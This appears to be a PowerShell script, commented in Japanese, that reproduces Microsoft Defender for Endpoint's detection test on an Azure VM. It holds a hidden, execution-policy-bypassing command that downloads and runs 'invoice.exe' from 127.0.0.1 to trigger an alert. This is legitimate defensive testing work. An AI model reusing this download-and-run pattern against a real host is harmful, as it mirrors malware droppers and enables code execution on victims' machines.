# Defender for Endpoint の公式の検出テスト（Microsoft Learn「最近オンボードされたデバイスで検出テストを実行する」）
# az vm run-command invoke --scripts @detection-test.ps1 で実行する。
# 127.0.0.1 からのダウンロードと実行を試すだけで、実際には何もダウンロードされない。
New-Item -ItemType Directory -Force 'C:\test-MDATP-test' | Out-Null
$cmd = "powershell.exe -NoExit -ExecutionPolicy Bypass -WindowStyle Hidden `$ErrorActionPreference = 'silentlycontinue';(New-Object System.Net.WebClient).DownloadFile('http://127.0.0.1/1.exe', 'C:\\test-MDATP-test\\invoice.exe');Start-Process 'C:\\test-MDATP-test\\invoice.exe'"
$p = Start-Process -FilePath "$env:WINDIR\System32\cmd.exe" -ArgumentList '/c', $cmd -PassThru -WindowStyle Hidden
Start-Sleep 15
Get-Process powershell -ErrorAction SilentlyContinue | Where-Object { $_.Id -ne $PID } | ForEach-Object { Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue }
'started=' + (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ssZ') + ' pid=' + $p.Id
